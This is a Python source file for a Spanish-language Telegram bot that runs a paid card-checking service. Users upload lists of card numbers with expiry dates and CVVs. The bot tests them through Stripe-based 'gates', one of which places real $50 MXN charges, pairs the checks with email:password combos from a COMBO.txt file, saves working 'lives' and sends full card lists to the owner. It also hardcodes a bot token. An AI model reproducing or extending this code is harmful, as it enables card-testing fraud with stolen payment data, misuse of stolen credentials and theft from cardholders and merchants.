#!/usr/bin/env python3
from datetime import datetime
import os
import queue
import random
import re
import sys
import threading
import time
from telebot import apihelper, TeleBot
from telebot.types import InlineKeyboardButton, InlineKeyboardMarkup

from gates import procesar_gate_ecopil, procesar_gate_stripe_api

# Activar reintentos automáticos en fallas de red de Telegram
apihelper.RETRY_ON_ERROR = True

# Detectar ruta (Railway o Local)
if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

# =========================================================
# CONFIGURACIÓN DESDE VARIABLES DE ENTORNO (RAILWAY)
# =========================================================
TOKEN = os.getenv("TOKEN", "8531578967:AAEZykF8G26VsWB2C27h-ign6P3X7-Xrx0s")
PROPIETARIO_ID_ENV = os.getenv("PROPIETARIO_ID", "5504611412")
try:
    PROPIETARIO_ID = int(PROPIETARIO_ID_ENV)
except ValueError:
    PROPIETARIO_ID = 5504611412

bot = TeleBot(TOKEN)

# =========================================================
# CONFIGURACIÓN DE LOS 2 GATES
# =========================================================
GATES_CONFIG = {
    "stripe_api": {
        "nombre": "CHECK_CCS (API STRIPE)",
        "nombre_corto": "STRIPE API",
        "costo_success": 4.0,
        "costo_fail": 0.0,
        "requiere_combo": True,
        "sleep_cola_vacia": 1,
        "descripcion_cargo": "Verificación de tarjeta aprobada ✅",
        "descripcion_fallo": "Tarjeta rechazada ❌",
    },
    "ecopil": {
        "nombre": "STRIPE CHARGED ($50 MXN)",
        "nombre_corto": "STRIPE CHARGED",
        "costo_success": 5.0,
        "costo_fail": 0.5,
        "requiere_combo": False,
        "sleep_cola_vacia": 10,
        "descripcion_cargo": "Se realizó un cargo exitoso de <b>$50 MXN</b> ✅",
        "descripcion_fallo": "El cargo de <b>$50 MXN</b> no se pudo procesar ❌",
    },
}

# Estado global del bot
estado = {
    "en_progreso": False,
    "detener": False,
    "gate_actual": "stripe_api",
    "total": 0,
    "procesados": 0,
    "exitosos": 0,
    "fallidos": 0,
    "lista_exitos": [],
    "lista_fallos": [],
    "usuario_actual": "Anónimo",
    "chat_id_actual": None,
    "user_id_actual": None,
}
estado_lock = threading.Lock()
cola_tareas = queue.Queue()
usuarios_espera_alerta = set()
espera_lock = threading.Lock()

# Contadores globales
contador_fail = 0
contador_success = 0
contador_expiradas = 0

# =========================================================
# RUTAS PERSISTENTES (VOLUMEN DE RAILWAY)
# =========================================================
DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

ARCHIVO_CLIENTES = os.path.join(DATA_DIR, "clientes.txt")
LIVES_FILE = os.path.join(DATA_DIR, "lives.txt")
FAIL_FILE = os.path.join(DATA_DIR, "fail.txt")

creditos_lock = threading.Lock()
CREDITOS_INICIALES = 40.0  # 🎁 Créditos gratis para nuevos usuarios


def formatear_saldo(valor):
    """Formatea el saldo mostrando decimales solo si existen (ej. 39.5 o 40)."""
    if valor is None:
        return "0"
    val_float = round(float(valor), 2)
    return int(val_float) if val_float.is_integer() else val_float


def notificar_propietario(mensaje):
    """Envía un mensaje de log/reporte al propietario."""
    try:
        bot.send_message(PROPIETARIO_ID, mensaje, parse_mode="HTML")
    except Exception as e:
        print(f"Error al notificar al propietario: {e}")


def cargar_clientes():
    clientes = {}
    if not os.path.exists(ARCHIVO_CLIENTES):
        return clientes
    with open(ARCHIVO_CLIENTES, "r", encoding="utf-8") as f:
        for linea in f:
            linea = linea.strip()
            if not linea or linea.startswith("#"):
                continue
            partes = [p.strip() for p in linea.split(",")]
            if len(partes) >= 3:
                uid, uname, creds = partes[:3]
                try:
                    clientes[uid] = {"username": uname, "creditos": round(float(creds), 2)}
                except ValueError:
                    pass
    return clientes


def guardar_clientes(clientes):
    with open(ARCHIVO_CLIENTES, "w", encoding="utf-8") as f:
        for uid, data in clientes.items():
            saldo_guardar = formatear_saldo(data["creditos"])
            f.write(f"{uid},{data['username']},{saldo_guardar}\n")


def obtener_saldo(user_id):
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            return clientes[user_str]["creditos"]
        return None


def registrar_usuario(user_id, username):
    """Registra al usuario y le otorga 40 créditos gratis si es su primera vez."""
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        clean_uname = (username or "anonimo").lstrip("@")

        if user_str in clientes:
            if clientes[user_str]["username"] != clean_uname:
                clientes[user_str]["username"] = clean_uname
                guardar_clientes(clientes)
            return False, clientes[user_str]["creditos"]

        clientes[user_str] = {"username": clean_uname, "creditos": CREDITOS_INICIALES}
        guardar_clientes(clientes)

        notificar_propietario(
            f"👤 <b>NUEVO REGISTRO EN EL BOT (+{formatear_saldo(CREDITOS_INICIALES)} CRÉDITOS)</b>\n"
            f"• <b>Usuario:</b> @{clean_uname}\n"
            f"• <b>ID:</b> <code>{user_id}</code>\n"
            f"• <b>Bono otorgado:</b> {formatear_saldo(CREDITOS_INICIALES)} créditos gratis"
        )
        return True, CREDITOS_INICIALES


def modificar_creditos_por_identificador(identificador, cantidad):
    """Permite sumar o restar créditos buscando por ID o Username."""
    with creditos_lock:
        clientes = cargar_clientes()
        id_buscado = str(identificador).strip().lstrip("@")

        user_key = None
        if id_buscado in clientes:
            user_key = id_buscado
        else:
            for uid, data in clientes.items():
                if data["username"].lower() == id_buscado.lower():
                    user_key = uid
                    break

        if not user_key:
            return False, "Usuario no encontrado en la base de datos."

        clientes[user_key]["creditos"] = round(clientes[user_key]["creditos"] + cantidad, 2)
        if clientes[user_key]["creditos"] < 0:
            clientes[user_key]["creditos"] = 0.0

        nuevo_saldo = clientes[user_key]["creditos"]
        guardar_clientes(clientes)
        return True, (user_key, clientes[user_key]["username"], nuevo_saldo)


def cobrar_creditos_por_resultado(user_id, es_exito, gate_id):
    cfg = GATES_CONFIG[gate_id]
    costo = cfg["costo_success"] if es_exito else cfg["costo_fail"]
    if costo == 0:
        return obtener_saldo(user_id) or 0, 0

    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            clientes[user_str]["creditos"] = round(
                max(0.0, clientes[user_str]["creditos"] - costo), 2
            )
            nuevo_saldo = clientes[user_str]["creditos"]
            guardar_clientes(clientes)
            return nuevo_saldo, costo
        return 0, costo


def validar_tarjeta(cc, mes, anio, cvv):
    if not (cc.isdigit() and len(cc) in [15, 16]):
        return False, "FORMATO_INVALIDO_CC"
    if not (mes.isdigit() and 1 <= int(mes) <= 12):
        return False, "FORMATO_INVALIDO_MES"
    if len(anio) == 2:
        anio_4 = f"20{anio}"
    elif len(anio) == 4:
        anio_4 = anio
    else:
        return False, "FORMATO_INVALIDO_ANIO"
    if not (cvv.isdigit() and len(cvv) in [3, 4]):
        return False, "FORMATO_INVALIDO_CVV"

    ahora = datetime.now()
    anio_int = int(anio_4)
    mes_int = int(mes)

    if anio_int < ahora.year or (anio_int == ahora.year and mes_int < ahora.month):
        return False, "EXPIRADA"

    return True, anio_4


def notificar_usuarios_en_espera():
    with espera_lock:
        if not usuarios_espera_alerta:
            return
        for u_id in list(usuarios_espera_alerta):
            try:
                bot.send_message(
                    u_id,
                    "🔔 <b>¡El sistema ya está libre!</b> Ya puedes enviar tu nuevo lote de tarjetas.",
                    parse_mode="HTML",
                )
            except Exception:
                pass
        usuarios_espera_alerta.clear()


def obtener_menu_principal():
    markup = InlineKeyboardMarkup()
    btn_gate1 = InlineKeyboardButton("⚡ CHECK_CCS (API STRIPE)", callback_data="btn_gate_stripe_api")
    btn_gate2 = InlineKeyboardButton("💳 STRIPE CHARGED ($50 MXN)", callback_data="btn_gate_ecopil")
    btn_saldo = InlineKeyboardButton("💰 Mis Créditos", callback_data="btn_saldo")
    btn_instrucciones = InlineKeyboardButton("📖 Instrucciones", callback_data="btn_instrucciones")
    btn_formato = InlineKeyboardButton("📌 Formato Correcto", url="https://t.me/filtro_carbon_bot")
    btn_comprar = InlineKeyboardButton("🛒 Comprar", url="https://t.me/Juanper33z")
    btn_grupo = InlineKeyboardButton("📢 Mi Grupo", url="https://t.me/+kIN_CgyaWP5lZDUx")

    markup.row(btn_gate1)
    markup.row(btn_gate2)
    markup.row(btn_saldo, btn_instrucciones)
    markup.row(btn_formato, btn_comprar)
    markup.row(btn_grupo)
    return markup


def generar_resumen_proceso(user_id=None):
    saldo_actual = formatear_saldo(obtener_saldo(user_id)) if user_id else "N/A"
    gate_cfg = GATES_CONFIG.get(estado["gate_actual"], GATES_CONFIG["stripe_api"])
    resumen = (
        f"📊 <b>RESUMEN DEL PROCESO — {gate_cfg['nombre_corto']}</b>\n"
        "─────────────────────────\n"
        f"<b>Total procesadas:</b> {estado['procesados']}/{estado['total']}\n"
        f"✅ <b>SUCCESS:</b> {estado['exitosos']}\n"
        f"❌ <b>FAIL:</b> {estado['fallidos']}\n"
        f"⏳ <b>EXPIRADAS:</b> {contador_expiradas}\n"
        "─────────────────────────\n"
        f"💰 <b>Saldo actual:</b> {saldo_actual} créditos\n"
    )
    return resumen


def generar_informe_propietario():
    saldo_usuario = formatear_saldo(obtener_saldo(estado["user_id_actual"])) if estado["user_id_actual"] else "N/A"
    gate_cfg = GATES_CONFIG.get(estado["gate_actual"], GATES_CONFIG["stripe_api"])

    informe = f"🏁 <b>REPORTES Y RESULTADOS DE LOTE — {gate_cfg['nombre_corto']}</b>\n"
    informe += f"👤 <b>Usuario:</b> @{estado['usuario_actual']} (<code>{estado['user_id_actual']}</code>)\n"
    informe += f"💰 <b>Saldo restante:</b> {saldo_usuario} cr.\n"
    informe += f"📊 <b>Totales:</b> {estado['procesados']}/{estado['total']} (✅ {estado['exitosos']} | ❌ {estado['fallidos']})\n\n"

    informe += "🟢 <b>ÉXITOS (LIVES):</b>\n"
    if estado["lista_exitos"]:
        for item in estado["lista_exitos"]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
    else:
        informe += "<i>Ninguna tarjeta aprobada.</i>\n"

    informe += "\n🔴 <b>FALLOS (FAILS):</b>\n"
    if estado["lista_fallos"]:
        for item in estado["lista_fallos"][:25]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
        if len(estado["lista_fallos"]) > 25:
            informe += f"<i>...y {len(estado['lista_fallos']) - 25} fallos más.</i>\n"
    else:
        informe += "<i>Sin fallos registrados.</i>\n"

    return informe


def solicitar_datos_ccs(chat_id, user_id, gate_id):
    saldo = obtener_saldo(user_id)
    if saldo is None:
        bot.send_message(chat_id, "❌ No estás registrado. Escribe /start primero.")
        return

    cfg = GATES_CONFIG[gate_id]
    minimo_necesario = max(cfg["costo_success"], cfg["costo_fail"])

    if saldo < minimo_necesario:
        bot.send_message(
            chat_id,
            f"⛔ <b>Saldo insuficiente para iniciar en {cfg['nombre_corto']}:</b> "
            f"Tienes <b>{formatear_saldo(saldo)} créditos</b> y necesitas al menos <b>{formatear_saldo(minimo_necesario)} créditos</b> para procesar.",
            parse_mode="HTML",
        )
        return

    with estado_lock:
        if estado["en_progreso"]:
            markup_aviso = InlineKeyboardMarkup()
            markup_aviso.add(InlineKeyboardButton("🔔 Avisarme cuando esté libre", callback_data="btn_avisar"))
            bot.send_message(
                chat_id,
                "⚠️ Ya hay un proceso de verificación en ejecución. ¿Deseas que te avise en cuanto quede desocupado?",
                reply_markup=markup_aviso,
            )
            return

    costo_fail_txt = "GRATIS" if cfg["costo_fail"] == 0 else f"{formatear_saldo(cfg['costo_fail'])} créditos"
    msg = bot.send_message(
        chat_id,
        f"📋 <b>Gate {cfg['nombre']} Activo</b>\n"
        f"💳 <b>Saldo disponible: {formatear_saldo(saldo)} créditos</b>\n"
        f"<i>(Costo: {formatear_saldo(cfg['costo_success'])} créditos por SUCCESS | Fails: {costo_fail_txt})</i>\n\n"
        "Envía tus tarjetas en formato <code>CC|MM|AAAA|CVV</code> o sube un archivo <code>.txt</code>:\n"
        "<i>(Si tu lista está desordenada, puedes formatearla con @filtro_carbon_bot)</i>",
        parse_mode="HTML",
    )
    bot.register_next_step_handler(msg, lambda m: recibir_datos_lote(m, gate_id))


def worker_principal():
    while True:
        if estado["detener"]:
            time.sleep(0.5)
            continue

        if cola_tareas.empty():
            time.sleep(1)
            continue

        tarea = cola_tareas.get()
        try:
            chat_id = tarea.get("chat_id")
            user_id = tarea.get("user_id")
            linea_cc = tarea.get("linea_cc")
            gate_id = tarea.get("gate_id", "stripe_api")
            cfg = GATES_CONFIG[gate_id]

            if user_id:
                saldo_actual = obtener_saldo(user_id)
                minimo_req = max(cfg["costo_success"], cfg["costo_fail"])
                if saldo_actual is None or saldo_actual < minimo_req:
                    with estado_lock:
                        estado["en_progreso"] = False
                    bot.send_message(
                        chat_id,
                        f"⛔ <b>Proceso detenido:</b> Tu saldo actual es de <b>{formatear_saldo(saldo_actual)} créditos</b> "
                        f"y necesitas al menos <b>{formatear_saldo(minimo_req)} créditos</b> para continuar procesando.",
                        parse_mode="HTML",
                    )
                    while not cola_tareas.empty():
                        try:
                            cola_tareas.get_nowait()
                            cola_tareas.task_done()
                        except queue.Empty:
                            break
                    continue

            if gate_id == "ecopil":
                exito, mensaje_resultado = procesar_gate_ecopil(linea_cc, LIVES_FILE, FAIL_FILE)
            else:
                correo = tarea.get("correo")
                password = tarea.get("password")
                exito, mensaje_resultado = procesar_gate_stripe_api(
                    correo, password, linea_cc, LIVES_FILE, FAIL_FILE
                )

            if user_id:
                cobrar_creditos_por_resultado(user_id, exito, gate_id)

            with estado_lock:
                estado["procesados"] += 1
                if exito:
                    estado["exitosos"] += 1
                    estado["lista_exitos"].append({"cc": linea_cc, "msg": mensaje_resultado})
                else:
                    estado["fallidos"] += 1
                    estado["lista_fallos"].append({"cc": linea_cc, "msg": mensaje_resultado})

            notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_resultado, gate_id)

            with estado_lock:
                if estado["procesados"] >= estado["total"] or estado["detener"]:
                    estado["en_progreso"] = False
                    if estado["procesados"] >= estado["total"]:
                        resumen_final = generar_resumen_proceso(user_id)
                        bot.send_message(
                            chat_id,
                            "🏁 <b>¡Proceso completado con éxito!</b>\n\n" + resumen_final,
                            parse_mode="HTML",
                        )
                        notificar_propietario(generar_informe_propietario())
                        notificar_usuarios_en_espera()

        except Exception as e:
            print(f"Error en worker HTTP: {e}")
        finally:
            cola_tareas.task_done()

        time.sleep(1)


def notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_detectado, gate_id):
    if not chat_id:
        return
    cfg = GATES_CONFIG[gate_id]

    if gate_id == "ecopil":
        if exito:
            mensaje = (
                f"⚡ <b>GATE: {cfg['nombre_corto']}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"STATUS: <b>SUCCESS✅</b>\n"
                f"💳 <code>{linea_cc}</code>\n"
                f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
                f"💵 <b>Cargo:</b> {cfg['descripcion_cargo']}\n"
                f"💎 <b>Costo:</b> -{formatear_saldo(cfg['costo_success'])} créditos\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👑 <b>Creador:</b> @juanper33z"
            )
        else:
            mensaje = (
                f"⚡ <b>GATE: {cfg['nombre_corto']}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"STATUS: <b>FAIL❌</b>\n"
                f"💳 <code>{linea_cc}</code>\n"
                f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
                f"🚫 <b>Estado de cargo:</b> {cfg['descripcion_fallo']}\n"
                f"💎 <b>Costo:</b> -{formatear_saldo(cfg['costo_fail'])} créditos\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👑 <b>Propietario:</b> @juanper33z"
            )
    else:
        status_texto = "SUCCESS✅" if exito else "FAIL❌"
        mensaje = (
            f"⚡ <b>GATE: {cfg['nombre_corto']}</b>\n"
            f"STATUS: {status_texto}\n"
            f"💳 <code>{linea_cc}</code>\n"
            f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>"
        )

    try:
        bot.send_message(chat_id, mensaje, parse_mode="HTML")
    except Exception:
        pass


def recibir_datos_lote(message, gate_id):
    chat_id = message.chat.id
    user_id = message.from_user.id
    username = message.from_user.username or "Anonimo"
    cfg = GATES_CONFIG[gate_id]
    texto_entrada = ""

    if message.document:
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded_file = bot.download_file(file_info.file_path)
            texto_entrada = downloaded_file.decode("utf-8", errors="ignore")
        except Exception as e:
            bot.send_message(chat_id, f"❌ Error al leer el archivo: {e}")
            return
    elif message.text:
        if message.text.startswith("/"):
            return
        texto_entrada = message.text

    if not texto_entrada.strip():
        bot.send_message(chat_id, "⚠️ No se recibió texto válido.")
        return

    patron = re.compile(r'(\d{15,16})[|/]?\s*(\d{2})[|/]\s*(\d{2,4})[|/]\s*(\d{3,4})')

    tarjetas_validas = []
    tarjetas_rechazadas = []

    for linea in texto_entrada.splitlines():
        linea = linea.strip()
        if not linea:
            continue
        coincidencia = patron.search(linea)
        if not coincidencia:
            tarjetas_rechazadas.append((linea, "FORMATO_MAL"))
            continue

        cc, mes, anio, cvv = coincidencia.groups()
        es_valida, resultado = validar_tarjeta(cc, mes, anio, cvv)

        if es_valida:
            linea_limpia = f"{cc}|{mes}|{resultado}|{cvv}"
            tarjetas_validas.append(linea_limpia)
        else:
            tarjetas_rechazadas.append((linea, resultado))

    if tarjetas_rechazadas:
        reporte_descartes = "⚠️ <b>Tarjetas omitidas (Sin cobro de créditos):</b>\n\n"
        for item, motivo in tarjetas_rechazadas[:20]:
            reporte_descartes += f"❌ <code>{item}</code> ➔ <b>{motivo}</b>\n"
        bot.send_message(chat_id, reporte_descartes, parse_mode="HTML")

    if not tarjetas_validas:
        bot.send_message(
            chat_id,
            "⛔ Ninguna tarjeta válida para procesar.\n\n"
            "💡 Si tienes un texto sin formato, usa @filtro_carbon_bot para ordenarlos.",
            parse_mode="HTML",
        )
        return

    combos = []
    if cfg["requiere_combo"]:
        combos_path = os.path.join(BASE_DIR, "COMBO.txt")
        if not os.path.exists(combos_path):
            bot.send_message(chat_id, "❌ No se encontró el archivo <code>COMBO.txt</code> en el servidor.", parse_mode="HTML")
            return

        with open(combos_path, "r", encoding="utf-8") as f:
            combos = [l.strip() for l in f if ":" in l and l.strip()]

        if not combos:
            bot.send_message(chat_id, "❌ El archivo <code>COMBO.txt</code> está vacío.", parse_mode="HTML")
            return

    # Limpiar la cola antes de insertar nuevas tareas
    while not cola_tareas.empty():
        try:
            cola_tareas.get_nowait()
            cola_tareas.task_done()
        except queue.Empty:
            break

    with estado_lock:
        estado["en_progreso"] = True
        estado["detener"] = False
        estado["gate_actual"] = gate_id
        estado["total"] = len(tarjetas_validas)
        estado["procesados"] = 0
        estado["exitosos"] = 0
        estado["fallidos"] = 0
        estado["lista_exitos"] = []
        estado["lista_fallos"] = []
        estado["usuario_actual"] = username
        estado["chat_id_actual"] = chat_id
        estado["user_id_actual"] = user_id

    global contador_expiradas
    contador_expiradas += len([r for r in tarjetas_rechazadas if r[1] == "EXPIRADA"])

    for linea_cc in tarjetas_validas:
        tarea = {
            "gate_id": gate_id,
            "linea_cc": linea_cc,
            "chat_id": chat_id,
            "user_id": user_id,
        }
        if cfg["requiere_combo"]:
            linea_combo = random.choice(combos)
            try:
                correo, password = linea_combo.split(":", 1)
                tarea["correo"] = correo.strip()
                tarea["password"] = password.strip()
            except ValueError:
                continue

        cola_tareas.put(tarea)

    bot.send_message(
        chat_id,
        f"🚀 <b>Lote aceptado:</b> {len(tarjetas_validas)} tarjetas en cola (<b>{cfg['nombre']}</b>).",
        parse_mode="HTML",
    )

    notificar_propietario(
        f"🚀 <b>NUEVO CHEQUEO INICIADO ({cfg['nombre_corto']})</b>\n"
        f"• <b>Usuario:</b> @{username} (<code>{user_id}</code>)\n"
        f"• <b>Total de CCs:</b> {len(tarjetas_validas)}"
    )


@bot.message_handler(commands=["start"])
def cmd_start(message):
    uid = message.from_user.id
    uname = message.from_user.username
    creado, saldo = registrar_usuario(uid, uname)

    msg = f"👋 ¡Hola {message.from_user.first_name}!\n\n"
    if creado:
        msg += f"🎉 <b>¡Bienvenido! Se te han otorgado {formatear_saldo(CREDITOS_INICIALES)} créditos gratis</b> por registrarte.\n\n"
    msg += (
        f"💰 <b>Tus créditos actuales:</b> <code>{formatear_saldo(saldo)}</code>\n"
        f"⚡ <b>Gates disponibles:</b> 2 activos\n\n"
        "Selecciona un gate o una opción del menú:"
    )
    bot.send_message(message.chat.id, msg, parse_mode="HTML", reply_markup=obtener_menu_principal())


@bot.message_handler(commands=["id", "me", "perfil"])
def cmd_mi_perfil(message):
    """Muestra al cliente su ID, su Username y sus créditos actuales."""
    uid = message.from_user.id
    uname = message.from_user.username or "Sin usuario"
    registrar_usuario(uid, message.from_user.username)
    saldo = obtener_saldo(uid)

    texto = (
        "👤 <b>TUS DATOS DE PERFIL</b>\n"
        "─────────────────────────\n"
        f"• <b>Nombre:</b> {message.from_user.first_name}\n"
        f"• <b>Username:</b> @{uname}\n"
        f"• <b>ID de Telegram:</b> <code>{uid}</code>\n"
        f"• <b>Créditos disponibles:</b> <b>{formatear_saldo(saldo)}</b> 💰"
    )
    bot.send_message(message.chat.id, texto, parse_mode="HTML")


@bot.message_handler(commands=["creditos", "credit"])
def cmd_gestion_creditos(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del administrador.")
        return

    partes = message.text.split()
    if len(partes) < 3:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso incorrecto del comando.</b>\n\n"
            "Formatos válidos:\n"
            "• <code>/creditos ID_o_Username +20</code> (para sumar)\n"
            "• <code>/creditos ID_o_Username -10</code> (para restar)\n"
            "• <code>/creditos ID_o_Username 50</code> (establece/suma directa)",
            parse_mode="HTML",
        )
        return

    identificador = partes[1]
    param_cant = partes[2]

    try:
        if param_cant.startswith("+"):
            cantidad = float(param_cant[1:])
        elif param_cant.startswith("-"):
            cantidad = -float(param_cant[1:])
        else:
            cantidad = float(param_cant)
    except ValueError:
        bot.send_message(message.chat.id, "❌ Cantidad inválida. Debe ser un número (ej: <code>+20</code> o <code>-10</code>).", parse_mode="HTML")
        return

    exito, resultado = modificar_creditos_por_identificador(identificador, cantidad)
    if not exito:
        bot.send_message(message.chat.id, f"❌ {resultado}", parse_mode="HTML")
        return

    uid_afectado, uname_afectado, nuevo_saldo = resultado
    cant_fmt = formatear_saldo(cantidad)
    signo_str = f"+{cant_fmt}" if cantidad >= 0 else str(cant_fmt)

    bot.send_message(
        message.chat.id,
        f"✅ <b>CRÉDITOS ACTUALIZADOS CON ÉXITO</b>\n\n"
        f"• <b>Usuario:</b> @{uname_afectado}\n"
        f"• <b>ID:</b> <code>{uid_afectado}</code>\n"
        f"• <b>Modificación:</b> <code>{signo_str}</code> créditos\n"
        f"• <b>Nuevo saldo total:</b> <b>{formatear_saldo(nuevo_saldo)}</b> créditos",
        parse_mode="HTML",
    )

    try:
        bot.send_message(
            int(uid_afectado),
            f"🔔 <b>¡El administrador ha actualizado tus créditos!</b>\n\n"
            f"• <b>Cambio:</b> <code>{signo_str}</code> créditos\n"
            f"• <b>Tu nuevo saldo:</b> <b>{formatear_saldo(nuevo_saldo)}</b> créditos",
            parse_mode="HTML",
        )
    except Exception:
        pass


@bot.message_handler(commands=["anuncio", "broadcast"])
def cmd_anuncio(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del propietario.")
        return

    texto_anuncio = ""
    if message.reply_to_message:
        texto_anuncio = message.reply_to_message.text or message.reply_to_message.caption
    else:
        partes = message.text.split(maxsplit=1)
        if len(partes) > 1:
            texto_anuncio = partes[1]

    if not texto_anuncio:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso correcto:</b>\n"
            "• <code>/anuncio Tu mensaje aquí</code>\n"
            "• O responde a un mensaje con <code>/anuncio</code>",
            parse_mode="HTML",
        )
        return

    clientes = cargar_clientes()
    if not clientes:
        bot.send_message(message.chat.id, "❌ No hay usuarios registrados.", parse_mode="HTML")
        return

    enviados = 0
    fallidos = 0

    msg_estado = bot.send_message(message.chat.id, "📢 <b>Enviando anuncio masivo...</b>", parse_mode="HTML")

    for uid in list(clientes.keys()):
        try:
            bot.send_message(
                int(uid),
                f"📢 <b>ANUNCIO DEL ADMINISTRADOR</b>\n\n{texto_anuncio}",
                parse_mode="HTML",
            )
            enviados += 1
            time.sleep(0.05)
        except Exception:
            fallidos += 1

    bot.edit_message_text(
        f"✅ <b>ANUNCIO ENVIADO CON ÉXITO</b>\n\n"
        f"• <b>Entregados:</b> {enviados}\n"
        f"• <b>Fallidos:</b> {fallidos}\n"
        f"• <b>Total en BD:</b> {len(clientes)}",
        chat_id=message.chat.id,
        message_id=msg_estado.message_id,
        parse_mode="HTML",
    )


@bot.message_handler(commands=["stop", "detener", "parar"])
def cmd_stop_proceso(message):
    user_id = message.from_user.id
    chat_id = message.chat.id

    with estado_lock:
        if not estado["en_progreso"]:
            bot.send_message(chat_id, "⚠️ No hay ningún proceso en ejecución.")
            return
        estado["detener"] = True
        estado["en_progreso"] = False

    while not cola_tareas.empty():
        try:
            cola_tareas.get_nowait()
            cola_tareas.task_done()
        except queue.Empty:
            break

    bot.send_message(chat_id, "🛑 <b>El proceso ha sido detenido por el usuario.</b>", parse_mode="HTML")
    resumen_texto = generar_resumen_proceso(user_id)
    bot.send_message(chat_id, resumen_texto, parse_mode="HTML")

    notificar_propietario(f"🛑 <b>Proceso detenido manualmente</b> por @{message.from_user.username or 'Anonimo'}")
    notificar_usuarios_en_espera()


@bot.callback_query_handler(func=lambda call: True)
def callback_listener(call):
    chat_id = call.message.chat.id
    user_id = call.from_user.id

    try:
        bot.answer_callback_query(call.id)
    except Exception:
        pass

    if call.data == "btn_gate_stripe_api":
        solicitar_datos_ccs(chat_id, user_id, "stripe_api")
    elif call.data == "btn_gate_ecopil":
        solicitar_datos_ccs(chat_id, user_id, "ecopil")
    elif call.data == "btn_saldo":
        saldo = obtener_saldo(user_id)
        bot.send_message(chat_id, f"💰 Tienes <b>{formatear_saldo(saldo)}</b> créditos disponibles.", parse_mode="HTML")
    elif call.data == "btn_instrucciones":
        inst = (
            "📖 <b>GUÍA Y SISTEMA DE CRÉDITOS (2 GATES)</b>\n\n"
            "1️⃣ <b>CHECK_CCS (API STRIPE):</b>\n"
            "• ✅ <b>SUCCESS:</b> 4 créditos\n"
            "• ❌ <b>FAIL:</b> GRATIS (0 créditos)\n\n"
            "2️⃣ <b>STRIPE CHARGED ($50 MXN):</b>\n"
            "• ✅ <b>SUCCESS:</b> 5 créditos (Cargo $50 MXN)\n"
            "• ❌ <b>FAIL:</b> 0.5 créditos\n\n"
            "📌 <b>FORMATO ACEPTADO:</b>\n"
            "Envía una tarjeta o archivo <code>.txt</code> en formato:\n"
            "<code>CC|MM|AAAA|CVV</code>\n"
            "💡 <i>Ordena listas desordenadas en @filtro_carbon_bot</i>\n\n"
            "🎁 <b>Bono de Bienvenida:</b> 40 créditos gratis al registrarte.\n"
            "⏳ <b>Expiradas / Formato Inválido:</b> Se descartan sin costo.\n\n"
            "🔍 <b>COMANDOS DISPONIBLES:</b>\n"
            "• /id (o /me) ➔ Muestra tu ID, usuario y créditos.\n"
            "• /stop ➔ Detiene el lote en curso."
        )
        bot.send_message(chat_id, inst, parse_mode="HTML")
    elif call.data == "btn_avisar":
        with espera_lock:
            usuarios_espera_alerta.add(chat_id)
        bot.send_message(chat_id, "🔔 Te notificaremos cuando el bot esté libre.", parse_mode="HTML")


if __name__ == "__main__":
    threading.Thread(target=worker_principal, daemon=True, name="Worker-HTTP").start()
    print("🤖 Bot Multi-Gate (Railway Ready) en marcha...")
    bot.infinity_polling(timeout=20, long_polling_timeout=10)
